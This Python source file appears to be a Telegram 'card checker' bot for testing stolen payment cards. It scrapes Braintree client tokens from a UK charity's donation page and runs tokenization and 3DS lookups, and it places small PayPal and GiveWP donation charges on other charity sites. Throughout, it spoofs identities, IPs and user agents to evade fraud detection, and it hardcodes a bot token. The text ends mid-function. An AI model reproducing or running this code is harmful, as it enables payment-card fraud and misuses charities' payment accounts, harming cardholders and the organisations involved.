import telebot
from telebot import types
import os
import re
import time
import random
import string
import asyncio
import httpx
import requests
import json
import threading
import base64
from urllib.parse import urlparse
from fake_useragent import UserAgent
from datetime import datetime
from faker import Faker

fake = Faker()

# ==================== Braintree Config ====================
SITE_URL = "https://cllsupport.org.uk"
DONATE_URL = f"{SITE_URL}/donate/"
BRAINTREE_GRAPHQL = "https://payments.braintree-api.com/graphql"
BRAINTREE_API = "https://api.braintreegateway.com"

STATUS_MAP = {
    "authenticate_successful": "PASSED",
    "authenticate_attempt_successful": "PASSED",
    "challenge_required": "OTP_REQUIRED",
    "authenticate_frictionless_failed": "OTP_REQUIRED",
    "lookup_card_error": "NOT_ENROLLED",
    "authenticate_rejected": "DECLINED",
    "lookup_error": "ERROR",
    "authenticate_unavailable": "NOT_ENROLLED",
    "authenticate_error": "ERROR",
    "no_response": "FAILED",
}

STATUS_EMOJI = {
    "PASSED": "✅",
    "OTP_REQUIRED": "🔐",
    "NOT_ENROLLED": "⚠️",
    "DECLINED": "🚫",
    "FAILED": "❌",
    "ERROR": "❌",
}

# ==================== Settings ====================
TOKEN = '8840828420:AAEzYToODDQIt-gSl89FmaDNhytOH9t4W6M'
ADMINS = [6843321125]
VIP_USERS = {}
ALL_USERS = set()
GATEWAYS = []
stop_users = {}
last_check_time = {}
ANTI_SPAM_SECONDS = 7
CODES = {}
gateway_index = 0
STRIPE_KEYS = {}
pending_files = {}
hit_counter = 0
HIT_CHAT_ID = -1002429830194
VIP_FILE_LIMIT = 2000

bot = telebot.TeleBot(TOKEN, parse_mode="HTML")

# ==================== Braintree Checker ====================
class BraintreeChecker:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/148.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml",
            "Accept-Language": "en-GB,en;q=0.9",
        })
        self.auth = None
        self.merch = None
        self.refresh()

    def refresh(self):
        try:
            r = self.session.get(DONATE_URL, timeout=20)
            m = re.search(r'name="clientToken"\s+value="([^"]+)"', r.text)
            if not m:
                m = re.search(r'var\s+wc_braintree_client_token\s*=\s*\["(.*?)"\]', r.text)
            if m:
                token_b64 = m.group(1)
                decoded = base64.b64decode(token_b64).decode("utf-8")
                data = json.loads(decoded)
                self.auth = data.get("authorizationFingerprint", "")
                self.merch = data.get("merchantId", "")
                return bool(self.auth and self.merch)
        except:
            pass
        return False

    def tokenize_card(self, cc, mm, yy, cvv):
        if len(yy) == 2:
            yy = "20" + yy

        query = """mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
            tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } }
        }"""

        variables = {
            "input": {
                "creditCard": {
                    "number": cc,
                    "expirationMonth": mm,
                    "expirationYear": yy,
                    "cvv": cvv,
                },
                "options": {"validate": False},
            }
        }

        headers = {
            "User-Agent": fake.user_agent(),
            "Accept": "application/json",
            "Authorization": f"Bearer {self.auth}",
            "Braintree-Version": "2018-05-10",
            "Content-Type": "application/json",
        }

        body = {
            "clientSdkMetadata": {
                "source": "client",
                "integration": "custom",
                "sessionId": str(fake.uuid4()),
            },
            "query": query,
            "variables": variables,
            "operationName": "TokenizeCreditCard",
        }

        resp = self.session.post(BRAINTREE_GRAPHQL, headers=headers, json=body, timeout=30)
        data = resp.json()

        if "errors" in data:
            err_msg = data["errors"][0].get("message", "Unknown")
            return None, None, None, err_msg

        token = data["data"]["tokenizeCreditCard"]["token"]
        card_info = data["data"]["tokenizeCreditCard"]["creditCard"]

        return token, card_info.get("last4", ""), card_info.get("brandCode", "VISA"), None

    def lookup_3ds(self, token, cc):
        url = f"{BRAINTREE_API}/merchants/{self.merch}/client_api/v1/payment_methods/{token}/three_d_secure/lookup"

        payload = {
            "amount": "1.00",
            "browserColorDepth": 24,
            "browserJavaEnabled": False,
            "browserJavascriptEnabled": True,
            "browserLanguage": "en-GB",
            "browserScreenHeight": 800,
            "browserScreenWidth": 360,
            "browserTimeZone": -345,
            "deviceChannel": "Browser",
            "additionalInfo": {
                "ipAddress": fake.ipv4(),
                "billingLine1": "New York",
                "billingCity": "New York",
                "billingState": "NY",
                "billingPostalCode": "10080",
                "billingCountryCode": "US",
                "billingPhoneNumber": "998773772",
                "billingGivenName": "John",
                "billingSurname": "Doe",
                "email": f"john{random.randint(100, 999)}@gmail.com",
            },
            "bin": cc[:6],
            "dfReferenceId": f"0_{fake.uuid4()}",
            "clientMetadata": {
                "requestedThreeDSecureVersion": "2",
                "sdkVersion": "web/3.115.1",
                "cardinalDeviceDataCollectionTimeElapsed": random.randint(400, 2000),
                "issuerDeviceDataCollectionTimeElapsed": random.randint(800, 5000),
                "issuerDeviceDataCollectionResult": True,
            },
            "authorizationFingerprint": self.auth,
            "braintreeLibraryVersion": "braintree/web/3.115.1",
            "_meta": {
                "merchantAppId": "cllsupport.org.uk",
                "platform": "web",
                "sdkVersion": "3.115.1",
                "source": "client",
                "integration": "custom",
                "integrationType": "custom",
                "sessionId": str(fake.uuid4()),
            },
        }

        resp = self.session.post(
            url,
            headers={
                "User-Agent": fake.user_agent(),
                "Accept": "application/json",
                "Content-Type": "application/json",
            },
            json=payload,
            timeout=45,
        )

        if resp.status_code in [200, 201] and resp.text.strip():
            return resp.json()
        return {}

    def parse_status(self, lookup):
        try:
            return lookup["paymentMethod"]["threeDSecureInfo"]["status"]
        except:
            lookup_str = json.dumps(lookup)
            for code in STATUS_MAP:
                if code in lookup_str:
                    return code
        return "no_response"

    def get_enrolled(self, lookup, result_code):
        try:
            enrolled_raw = lookup["paymentMethod"]["threeDSecureInfo"]["enrolled"]
            if enrolled_raw == "Y":
                return "ENROLLED"
            if enrolled_raw == "N":
                return "NOT_ENROLLED"
            if enrolled_raw == "U":
                return "UNKNOWN"
        except:
            pass

        enrolled_map = {
            "authenticate_successful": "ENROLLED",
            "authenticate_attempt_successful": "ENROLLED",
            "challenge_required": "ENROLLED",
            "authenticate_frictionless_failed": "ENROLLED",
            "lookup_card_error": "NOT_ENROLLED",
            "authenticate_rejected": "ENROLLED",
            "lookup_error": "NOT_ENROLLED",
            "authenticate_unavailable": "NOT_ENROLLED",
            "authenticate_error": "NOT_ENROLLED",
            "no_response": "UNKNOWN",
        }
        return enrolled_map.get(result_code, "UNKNOWN")

    def check_card(self, card_input):
        parts = card_input.strip().replace('/', '|').split('|')
        if len(parts) < 4:
            return {
                'status': 'ERROR',
                'message': 'INVALID_FORMAT',
                'brand': 'UNKNOWN',
                'last4': '0000',
                'enrolled': 'N/A',
                'time': 0,
            }

        cc = parts[0].strip()
        mm = parts[1].strip().zfill(2)
        yy = parts[2].strip()
        cvv = parts[3].strip()

        t0 = time.time()

        token, last4, brand, err = self.tokenize_card(cc, mm, yy, cvv)

        if not token:
            return {
                'status': 'FAILED',
                'message': err or 'TOKEN_FAILED',
                'brand': self.detect_brand(cc),
                'last4': cc[-4:],
                'enrolled': 'N/A',
                'time': time.time() - t0,
            }

        lookup = self.lookup_3ds(token, cc)
        result_code = self.parse_status(lookup)
        status = STATUS_MAP.get(result_code, "UNKNOWN")
        enrolled = self.get_enrolled(lookup, result_code)

        return {
            'status': status,
            'message': result_code,
            'brand': brand,
            'last4': last4,
            'enrolled': enrolled,
            'time': time.time() - t0,
        }

    @staticmethod
    def detect_brand(cc):
        if cc.startswith("4"):
            return "VISA"
        if cc.startswith("5"):
            return "MASTERCARD"
        if cc.startswith("3"):
            return "AMEX"
        return "DISCOVER"

bt_checker = BraintreeChecker()

# ==================== Premium Emoji ====================
PREMIUM_EMOJI_IDS = {
    "⚡": "6037229996622225123", "📌": "6037597564218384009", "🤖": "6039619012051082706",
    "🔥": "5206607081334906820", "💳": "5445353829304387411", "💵": "5197434882321567830",
    "❌": "6039615816595414817", "⏱": "5382194935057372936", "🏦": "5332455502917949981",
    "🌐": "5447410659077661506", "👤": "6041709716231429926", "🛡": "5197288647275071607",
    "👑": "5256143829672672750", "🔗": "5933844889652432294", "📊": "5231200819986047254",
    "🚀": "5195033767969839232", "💎": "5352836170709474118", "✅": "6034891730526935918",
    "👥": "6046639187636003094", "🦾": "6042051651462766312", "🌟": "5956369596528204273",
    "💰": "6125337376639161874", "🎉": "6039789659691688114", "🔈": "5388632425314140043",
    "😂": "5352615886131831104", "⭐": "6034999602925542852", "🎺": "5929509352095354418",
    "👁": "5976794472418121581", "💀": "5976323628038363401", "🛑": "5260293700088511294",
    "🧹": "5260293700088511294", "📁": "5260293700088511294", "🔧": "6026056450223116307",
    "📤": "6026056450223116307", "📥": "6026056450223116307", "😱": "5222466772061436244",
    "🎁": "6026316531967726726", "⏸": "6026056450223116307", "💸": "5231449120635370684",
    "🛍": "5229064374403998351", "🔜": "5440621591387980068", "⏹": "5359543311897998264",
    "ADMIN": "6125216237086579378", "GATE": "5929335569128623821", "BOT": "6039619012051082706",
    "VIP": "6039601162167000043", "TOOLS": "6026056450223116307",
    "PAYPAL": "5445353829304387411", "STRIPE": "5206607081334906820",
    "⛔": "6041670868252237690", "⏺": "6026056450223116307", "😬": "6125216237086579378",
    "💸️": "6122682287986317242",
}

def premium_emoji(text):
    if not text:
        return text
    result = text
    sorted_emojis = sorted(PREMIUM_EMOJI_IDS.keys(), key=len, reverse=True)
    for emoji in sorted_emojis:
        if emoji in result:
            doc_id = PREMIUM_EMOJI_IDS[emoji]
            result = result.replace(emoji, f'<tg-emoji emoji-id="{doc_id}">{emoji}</tg-emoji>')
    return result

def get_user_status(user_id):
    if user_id in ADMINS:
        return "Admin 👑"
    elif user_id in VIP_USERS and VIP_USERS[user_id] > time.time():
        return "Premium 💎"
    else:
        return "Free User 🤖"

# ==================== Ban System ====================
BLOCK_FILE = "blockusers.txt"

def load_blocked():
    if not os.path.exists(BLOCK_FILE):
        open(BLOCK_FILE, 'w').close()
        return set()
    with open(BLOCK_FILE, 'r') as f:
        return set(line.strip() for line in f if line.strip())

def save_blocked(blocked_set):
    with open(BLOCK_FILE, 'w') as f:
        for uid in blocked_set:
            f.write(f"{uid}\n")

def is_banned(user_id):
    return str(user_id) in load_blocked()

def add_ban(user_id):
    blocked = load_blocked()
    blocked.add(str(user_id))
    save_blocked(blocked)

def remove_ban(user_id):
    blocked = load_blocked()
    blocked.discard(str(user_id))
    save_blocked(blocked)

def banned_guard(message):
    if is_banned(message.from_user.id):
        try:
            bot.reply_to(message, premium_emoji("⛔ You can no longer use the bot. Please contact the admin."))
        except:
            pass
        return True
    return False

# ==================== BIN Info ====================
async def get_bin_info(bin_number):
    urls = [f"https://bins.antipublic.cc/bins/{bin_number}", f"https://lookup.binlist.net/{bin_number}"]
    for url in urls:
        try:
            async with httpx.AsyncClient(timeout=10) as client:
                r = await client.get(url)
            if r.status_code != 200:
                continue
            data = r.json()
            brand = data.get("scheme") or data.get("brand") or data.get("type")
            card_type = data.get("type") or data.get("card_type")
            bank = data.get("bank", {}).get("name") if isinstance(data.get("bank"), dict) else data.get("bank")
            country = data.get("country", {}).get("name") if isinstance(data.get("country"), dict) else data.get("country")
            if not bank:
                bank = data.get("issuer") or data.get("bank_name")
            if not country:
                country = data.get("country_name")
            if brand or bank or country:
                return (f"{brand or 'Unknown'} - {card_type or 'Unknown'}", bank or "Unknown", country or "Unknown")
        except:
            continue
        await asyncio.sleep(0.5)
    return "Unknown", "Unknown", "Unknown"

# ==================== PayPal ====================
UA = 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36'
api_semaphore = asyncio.Semaphore(6)

PAYPAL_RESPONSES = [
    'Payer cannot pay', 'INSUFFICIENT_FUNDS', 'ORDER_NOT_APPROVED',
    'TRANSACTION_REFUSED', 'PAYER_ACTION_REQUIRED', 'INSTRUMENT_DECLINED',
    'CARD_DECLINED', 'PAYMENT_DENIED', 'PAYER_CANNOT_PAY',
    'EXPIRED_CARD', 'INVALID_PAYMENT_METHOD', 'DO_NOT_HONOR',
    'ACCOUNT_CLOSED', 'LOST_OR_STOLEN', 'CVV2_FAILURE',
    'SUSPECTED_FRAUD', 'INVALID_ACCOUNT', 'REATTEMPT_NOT_PERMITTED',
    'ACCOUNT_BLOCKED_BY_ISSUER', 'PICKUP_CARD_SPECIAL_CONDITIONS',
    'GENERIC_DECLINE', 'COMPLIANCE_VIOLATION', 'TRANSACTION_NOT_PERMITTED',
    'INVALID_TRANSACTION', 'RESTRICTED_OR_INACTIVE_ACCOUNT',
    'SECURITY_VIOLATION', 'DECLINED_DUE_TO_UPDATED_ACCOUNT',
    'INVALID_OR_RESTRICTED_CARD', 'EXPIRED_CREDIT_CARD', 'CRYPTOGRAPHIC_FAILURE',
    'TRANSACTION_CANNOT_BE_COMPLETED', 'DECLINED_PLEASE_RETRY',
    'TX_ATTEMPTS_EXCEED_LIMIT', 'PAYER_ACCOUNT_LOCKED_OR_CLOSED',
    'DECLINED', 'CHARGE', 'UNPROCESSABLE_ENTITY', 'VALIDATION_ERROR',
    'INVALID_REQUEST', 'AUTHENTICATION_FAILURE', 'NOT_AUTHORIZED',
    'NOT_ENABLED_FOR_CARD_PROCESSING', 'CARD_TYPE_NOT_SUPPORTED',
    'MERCHANT_NOT_ENABLED', 'PAYEE_NOT_ENABLED_FOR_CARD_PROCESSING',
    'INVALID_CURRENCY', 'CURRENCY_NOT_SUPPORTED', 'AMOUNT_MISMATCH',
    'ITEM_TOTAL_MISMATCH', 'TAX_TOTAL_MISMATCH', 'SHIPPING_TOTAL_MISMATCH',
    'HANDLING_TOTAL_MISMATCH', 'INSURANCE_TOTAL_MISMATCH', 'SHIPPING_DISCOUNT_MISMATCH',
    'INVALID_PAYER_ID', 'INVALID_PAYEE_ID', 'INVALID_RESOURCE_ID',
    'INVALID_PARAMETER', 'INVALID_PARAMETER_SYNTAX', 'INVALID_STRING_LENGTH',
    'INVALID_STRING_FORMAT', 'MISSING_REQUIRED_PARAMETER', 'DUPLICATE_REQUEST_ID',
    'DUPLICATE_INVOICE_ID', 'MAX_NUMBER_OF_PAYMENT_ATTEMPTS_EXCEEDED',
    'PAYEE_ACCOUNT_RESTRICTED', 'PAYEE_ACCOUNT_INVALID', 'PAYEE_ACCOUNT_LOCKED_OR_CLOSED',
    'PAYEE_BLOCKED_TRANSACTION', 'PAYER_BLOCKED_TRANSACTION', 'PAYER_ACCOUNT_RESTRICTED',
    'PAYER_ACCOUNT_INVALID', 'UNSUPPORTED_INTENT', 'UNSUPPORTED_PAYMENT_INSTRUMENT',
    'UNSUPPORTED_SHIPPING_TYPE', 'SHIPPING_ADDRESS_INVALID', 'SHIPPING_OPTION_NOT_SUPPORTED',
    'MULTIPLE_SHIPPING_ADDRESS_NOT_SUPPORTED', 'MULTIPLE_SHIPPING_OPTION_SELECTED',
    'INVALID_PICKUP_ADDRESS', 'PICKUP_ADDRESS_INVALID', 'INVALID_SHIPPING_ADDRESS',
    'AUTHORIZATION_VOIDED', 'AUTHORIZATION_EXPIRED', 'AUTHORIZATION_DENIED',
    'AUTHORIZATION_CAPTURED', 'CAPTURE_FULLY_REFUNDED', 'CAPTURE_PARTIALLY_REFUNDED',
    'REFUND_NOT_PERMITTED', 'REFUND_DENIED', 'REFUND_FAILED',
    'TRANSACTION_ALREADY_REFUNDED', 'TRANSACTION_LIMIT_EXCEEDED',
    'BILLING_AGREEMENT_NOT_FOUND', 'BILLING_AGREEMENT_CANCELLED',
    'BILLING_AGREEMENT_EXPIRED', 'BILLING_AGREEMENT_FAILED',
    'INTERNAL_SERVER_ERROR', 'SERVICE_UNAVAILABLE', 'RESOURCE_NOT_FOUND',
    'METHOD_NOT_ALLOWED', 'NOT_ACCEPTABLE', 'UNSUPPORTED_MEDIA_TYPE',
    'RATE_LIMIT_REACHED', 'INSUFFICIENT_PERMISSIONS', 'INVALID_ACCESS_TOKEN',
    'EXPIRED_ACCESS_TOKEN', 'MALFORMED_REQUEST', 'UNKNOWN_ERROR',
]

class PayPalCommerce:
    def __init__(self, target_url=None):
        self.first_name = ["James", "John", "Robert", "Michael", "William", "David", "Richard", "Joseph", "Thomas", "Charles"]
        self.last_name = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller", "Davis", "Rodriguez", "Martinez"]
        self.donation = "1.00"
        self.currency = "USD"
        self.minimum_amount = "1.00"
        self.r = requests.Session()
        self.r.verify = False
        self.uu = UserAgent()
        self.client_id = None
        self.access_token = None
        self.client_token = None
        self.form_data = {}
        self.ajax_url = None
        self.cookies = {}
        self._cached_html = ""
        self.target_url = target_url if target_url else 'https://www.sandiegoyokohamasistercity.org/donations/donation-form/'
        self.url = urlparse(self.target_url).netloc
        self.inurl = urlparse(self.target_url).path
        if urlparse(self.target_url).query:
            self.inurl += f"?{urlparse(self.target_url).query}"
        self.email = f"{random.choice(self.first_name)}{random.randint(100,999)}@gmail.com"
        self.is_valid_gateway = True
        self.gateway_type = 'paypal-commerce'
        self._init_and_extract()
        self._get_access_token()
        self._get_client_token()

    def _is_not_paypal_page(self, html):
        if not html:
            return True
        indicators = ['paypal', 'client-id', 'client_id', 'admin-ajax', 'give-form', 'donation-form', 'give_paypal', 'paypal_commerce', 'givewp']
        return not any(ind in html.lower() for ind in indicators)

    def _detect_gateway_type(self, html):
        html_lower = html.lower()
        if 'paypal-commerce' in html_lower or 'paypal_commerce' in html_lower:
            self.gateway_type = 'paypal-commerce'
        elif 'paypal_donations' in html_lower or 'paypal-donations' in html_lower:
            self.gateway_type = 'paypal_donations'
        elif 'paypal_standard' in html_lower or 'paypal-standard' in html_lower:
            self.gateway_type = 'paypal_standard'
        elif 'paypal_express' in html_lower or 'paypal-express' in html_lower:
            self.gateway_type = 'paypal_express'
        elif 'paypal' in html_lower:
            self.gateway_type = 'paypal'

    def _find_donation_form(self, html):
        form_patterns = [
            r'<form[^>]*class=["\'][^"\']*give-form[^"\']*["\'][^>]*>(.*?)</form>',
            r'<form[^>]*id=["\'][^"\']*give-form[^"\']*["\'][^>]*>(.*?)</form>',
        ]
        form_html = None
        for pattern in form_patterns:
            match = re.search(pattern, html, re.DOTALL | re.IGNORECASE)
            if match:
                form_html = match.group(0)
                break
        if not form_html:
            return False
        form_id_match = re.search(r'name=["\']give-form-id["\'][^>]*value=["\']([^"\']+)["\']', form_html)
        if form_id_match:
            self.form_data['give-form-id'] = form_id_match.group(1)
        hash_match = re.search(r'name=["\']give-form-hash["\'][^>]*value=["\']([^"\']+)["\']', form_html)
        if hash_match:
            self.form_data['give-form-hash'] = hash_match.group(1)
        gateway_match = re.search(r'name=["\']give-gateway["\'][^>]*value=["\']([^"\']+)["\']', form_html)
        if gateway_match:
            gateway_val = gateway_match.group(1).lower()
            if 'paypal' in gateway_val:
                self.gateway_type = gateway_val
            else:
                return False
        else:
            radio_match = re.search(r'<input[^>]*name=["\']give-gateway["\'][^>]*value=["\']([^"\']*paypal[^"\']*)["\']', form_html, re.IGNORECASE)
            if radio_match:
                self.gateway_type = radio_match.group(1).lower()
            else:
                return False
        if 'admin-ajax.php' in html:
            self.ajax_url = f'https://{self.url}/wp-admin/admin-ajax.php'
        return True

    def _extract_client_id(self, html):
        patterns = [
            r'client-id="([^"]+)"',
            r'client_id["\']?\s*[:=]\s*["\']([^"\']+)',
            r'data-client-id="([^"]+)"',
            r'clientId["\']?\s*[:=]\s*["\']([A-Za-z0-9_-]{20,})',
        ]
        for pattern in patterns:
            match = re.search(pattern, html, re.IGNORECASE)
            if match:
                self.client_id = match.group(1)
                return

    def _extract_form_data(self, html):
        inputs = re.findall(r'<input[^>]*type="hidden"[^>]*name="([^"]+)"[^>]*value="([^"]*)"', html)
        for name, value in inputs:
            self.form_data[name] = value
        data_attrs = re.findall(r'data-([\w-]+)="([^"]+)"', html)
        for attr_name, attr_value in data_attrs:
            if any(k in attr_name.lower() for k in ['give', 'paypal', 'form', 'client', 'merchant', 'nonce', 'hash']):
                self.form_data[attr_name] = attr_value

    def _extract_ajax_url(self, html):
        if 'admin-ajax.php' in html:
            self.ajax_url = f'https://{self.url}/wp-admin/admin-ajax.php'
        elif 'wc-ajax' in html:
            self.ajax_url = f'https://{self.url}/?wc-ajax=checkout'

    def _extract_minimum_amount(self, html):
        patterns = [
            r'minimum donation amount of \$([\d.]+)',
            r'data-min-amount=["\']([\d.]+)["\']',
            r'data-minimum-amount=["\']([\d.]+)["\']',
            r'min-amount=["\']([\d.]+)["\']',
            r'name="give-form-minimum"[^>]*value="([^"]+)"',
        ]
        for pattern in patterns:
            match = re.search(pattern, html, re.IGNORECASE)
            if match:
                try:
                    val = match.group(1)
                    float(val)
                    self.minimum_amount = val
                    return
                except:
                    continue
        self.minimum_amount = "1.00"

    def _extract_currency(self, html):
        patterns = [
            r'name="give-currency"[^>]*value="([A-Z]{3})"',
            r'data-currency="([A-Z]{3})"',
            r'"currency"\s*:\s*"([A-Z]{3})"',
        ]
        for pattern in patterns:
            match = re.search(pattern, html, re.IGNORECASE)
            if match:
                self.currency = match.group(1).upper()
                return

    def _extract_levels_from_form(self, form_html):
        levels = []
        pattern1 = re.findall(r'data-price-id=["\']([^"\']+)["\'][^>]*data-price=["\']([^"\']+)["\']', form_html, re.IGNORECASE)
        for price_id, amount in pattern1:
            try:
                float(amount)
                levels.append((price_id, amount))
            except:
                pass
        pattern2 = re.findall(r'data-price=["\']([^"\']+)["\'][^>]*data-price-id=["\']([^"\']+)["\']', form_html, re.IGNORECASE)
        for amount, price_id in pattern2:
            try:
                float(amount)
                levels.append((price_id, amount))
            except:
                pass
        radios = re.findall(r'<input[^>]*type=["\']radio["\'][^>]*name=["\']give-amount["\'][^>]*>', form_html, re.IGNORECASE)
        for radio in radios:
            price_id_match = re.search(r'data-price-id=["\']([^"\']+)["\']', radio)
            value_match = re.search(r'value=["\']([^"\']+)["\']', radio)
            if price_id_match and value_match:
                try:
                    float(value_match.group(1))
                    levels.append((price_id_match.group(1), value_match.group(1)))
                except:
                    pass
        options = re.findall(r'<option[^>]*data-price-id=["\']([^"\']+)["\'][^>]*value=["\']([^"\']+)["\']', form_html, re.IGNORECASE)
        for price_id, amount in options:
            try:
                float(amount)
                levels.append((price_id, amount))
            except:
                pass
        return levels

    def _build_form_data_from_html(self, html):
        form_match = re.search(r'<form[^>]*class=["\'][^"\']*give-form[^"\']*["\'][^>]*>(.*?)</form>', html, re.DOTALL | re.IGNORECASE)
        if not form_match:
            return {}
        form_html = form_match.group(1)
        levels = self._extract_levels_from_form(form_html)
        selected_price_id = None
        selected_amount = None
        if levels:
            levels_sorted = sorted(levels, key=lambda x: float(x[1]))
            selected_price_id, selected_amount = levels_sorted[0]
        else:
            selected_amount = self.form_data.get('give-form-minimum') or self.minimum_amount
            selected_price_id = 'custom'
        selected_amount = re.sub(r'[^\d.]', '', str(selected_amount))
        data = {
            'give-form-id': self.form_data.get('give-form-id', ''),
            'give-form-hash': self.form_data.get('give-form-hash', ''),
            'give-gateway': self.gateway_type,
            'give-amount': selected_amount,
            'give-currency': self.currency,
            'payment-mode': self.gateway_type,
            'give-price-id': selected_price_id,
        }
        first_name = random.choice(self.first_name)
        last_name = random.choice(self.last_name)
        data['give_first'] = first_name
        data['give_last'] = last_name
        data['give_email'] = self.email
        title = random.choice(["Mr", "Mrs", "Ms", "Dr"])
        data['give_title'] = title
        inputs = re.findall(r'<(?:input|select|textarea)[^>]*name=["\']([^"\']+)["\'][^>]*>', form_html, re.IGNORECASE)
        optional_fields = {
            'give_company': '',
            'give_comment': '',
            'give_anonymous': '0',
            'give-address1': '123 Main Street',
            'give-city': 'New York City',
            'give-state': 'NY',
            'give-zip': '10001',
            'give-country': 'US',
            'give-phone': '2125551234',
            'give_agree_to_terms': '1',
            'give_tos_agree': '1',
        }
        for field_name, field_value in optional_fields.items():
            if field_name in inputs:
                data[field_name] = field_value
        return data

    def _init_and_extract(self):
        try:
            headers = {'user-agent': self.uu.random, 'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8', 'accept-language': 'en-US,en;q=0.9'}
            response = self.r.get(f'https://{self.url}{self.inurl}', headers=headers, timeout=15)
            self.cookies = dict(response.cookies)
            html = response.text
            self._cached_html = html
            if self._is_not_paypal_page(html):
                self.is_valid_gateway = False
                return
            self._detect_gateway_type(html)
            if not self._find_donation_form(html):
                self.is_valid_gateway = False
                return
            self._extract_client_id(html)
            self._extract_form_data(html)
            self._extract_ajax_url(html)
            self._extract_minimum_amount(html)
            self._extract_currency(html)
        except:
            self.is_valid_gateway = False

    def _get_access_token(self):
        if not self.client_id:
            return None
        try:
            headers = {'user-agent': self.uu.random, 'accept': 'application/json', 'content-type': 'application/x-www-form-urlencoded'}
            response = self.r.post('https://api-m.paypal.com/v1/oauth2/token', headers=headers, data={'grant_type': 'client_credentials'}, auth=(self.client_id, ''), timeout=15)
            if response.status_code == 200:
                self.access_token = response.json().get('access_token')
                return self.access_token
        except:
            pass
        return None

    def _get_client_token(self):
        if not self.ajax_url:
            return None
        try:
            actions = ['give_paypal_commerce_get_client_token', 'get_client_token', 'paypal_get_client_token']
            for action in actions:
                data = {'action': action, 'form-id': self.form_data.get('give-form-id', '')}
                headers = {'user-agent': self.uu.random, 'x-requested-with': 'XMLHttpRequest', 'origin': f'https://{self.url}', 'referer': f'https://{self.url}{self.inurl}', 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8'}
                response = self.r.post(self.ajax_url, data=data, headers=headers, cookies=self.cookies, timeout=15)
                if response.status_code == 200 and response.text:
                    try:
                        json_data = response.json()
                        if 'data' in json_data:
                            if isinstance(json_data['data'], dict):
                                self.client_token = json_data['data'].get('client_token') or json_data['data'].get('token')
                            elif isinstance(json_data['data'], str):
                                self.client_token = json_data['data']
                            if self.client_token:
                                return self.client_token
                    except:
                        pass
            return None
        except:
            return None

    def _create_order(self):
        if not self.is_valid_gateway:
            return None, "invalid_gateway"
        if self.ajax_url and self.form_data.get('give-form-hash'):
            order_id, err = self._create_order_givewp()
            if order_id:
                return order_id, None
            if err:
                return None, err
        if self.access_token:
            order_id, err = self._create_order_direct()
            if order_id:
                return order_id, None
            if err:
                return None, err
        return None, "all_order_methods_failed"

    def _create_order_givewp(self):
        if not self.ajax_url or not self.form_data.get('give-form-hash'):
            return None, "no_nonce_or_ajax"
        form_data = self._build_form_data_from_html(self._cached_html)
        headers = {
            'user-agent': self.uu.random,
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'x-requested-with': 'XMLHttpRequest',
            'origin': f'https://{self.url}',
            'referer': f'https://{self.url}{self.inurl}',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8'
        }
        params = {'action': 'give_paypal_commerce_create_order'}
        try:
            response = self.r.post(self.ajax_url, params=params, headers=headers, data=form_data, cookies=self.cookies, timeout=15)
            if response.status_code == 200 and response.text:
                try:
                    json_data = response.json()
                    if json_data.get('success'):
                        data_obj = json_data.get('data', {})
                        if isinstance(data_obj, dict) and 'id' in data_obj:
                            return data_obj['id'], None
                        elif isinstance(data_obj, str):
                            return data_obj, None
                    error_msg = None
                    if isinstance(json_data.get('data'), dict):
                        error_msg = json_data['data'].get('error')
                        if isinstance(error_msg, dict):
                            error_msg = error_msg.get('message') or error_msg.get('error')
                    if error_msg:
                        return None, f"create_order: {error_msg}"
                except:
                    return None, f"invalid_json: {response.text[:200]}"
        except Exception as e:
            return None, str(e)[:80]
        return None, "create_order: unknown"

    def _create_order_direct(self):
        if not self.access_token:
            return None, "no_access_token"
        try:
            headers = {'authorization': f'Bearer {self.access_token}', 'content-type': 'application/json', 'user-agent': self.uu.random, 'accept': 'application/json'}
            data = {'intent': 'CAPTURE', 'purchase_units': [{'amount': {'currency_code': self.currency, 'value': self.minimum_amount}}], 'application_context': {'shipping_preference': 'NO_SHIPPING', 'user_action': 'PAY_NOW'}}
            response = self.r.post('https://api-m.paypal.com/v2/checkout/orders', headers=headers, json=data, timeout=15)
            if response.status_code in [200, 201]:
                return response.json().get('id'), None
            return None, f"http_{response.status_code}"
        except Exception as e:
            return None, str(e)[:80]

    def _approve_order(self, order_id):
        if self.ajax_url and 'admin-ajax' in self.ajax_url:
            return self._approve_order_givewp(order_id)
        if self.access_token:
            try:
                headers = {'authorization': f'Bearer {self.access_token}', 'content-type': 'application/json', 'user-agent': self.uu.random}
                response = self.r.post(f'https://api-m.paypal.com/v2/checkout/orders/{order_id}/capture', headers=headers, timeout=15)
                return response
            except:
                pass
        return None

    def _approve_order_givewp(self, order_id):
        if not self.ajax_url:
            return None
        form_data = self._build_form_data_from_html(self._cached_html)
        headers = {
            'user-agent': self.uu.random,
            'accept': 'application/json, text/javascript, */*; q=0.01',
            'x-requested-with': 'XMLHttpRequest',
            'origin': f'https://{self.url}',
            'referer': f'https://{self.url}{self.inurl}',
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8'
        }
        params = {'action': 'give_paypal_commerce_approve_order', 'order': order_id}
        try:
            response = self.r.post(self.ajax_url, params=params, headers=headers, data=form_data, cookies=self.cookies, timeout=15)
            return response
        except:
            return None

    def _clean_response(self, text):
        if not text:
            return "DECLINED"
        text_strip = text.strip()
        text_lower = text_strip.lower()
        if text_lower == 'true':
            return 'CHARGE 1.0'
        try:
            approve_json = json.loads(text_strip)
            if isinstance(approve_json, dict):
                if approve_json.get('success') is True:
                    data = approve_json.get('data', {})
                    if isinstance(data, dict):
                        order = data.get('order', {})
                        if isinstance(order, dict):
                            order_status = str(order.get('status', '')).upper()
                            if order_status == 'COMPLETED':
                                return 'CHARGE 1.0'
        except:
            pass
        if 'insufficient' in text_lower:
            return 'INSUFFICIENT_FUNDS'
        for pr in PAYPAL_RESPONSES:
            if pr in text_strip.upper():
                if pr == 'ORDER_NOT_APPROVED':
                    return "Payer cannot pay for this transaction."
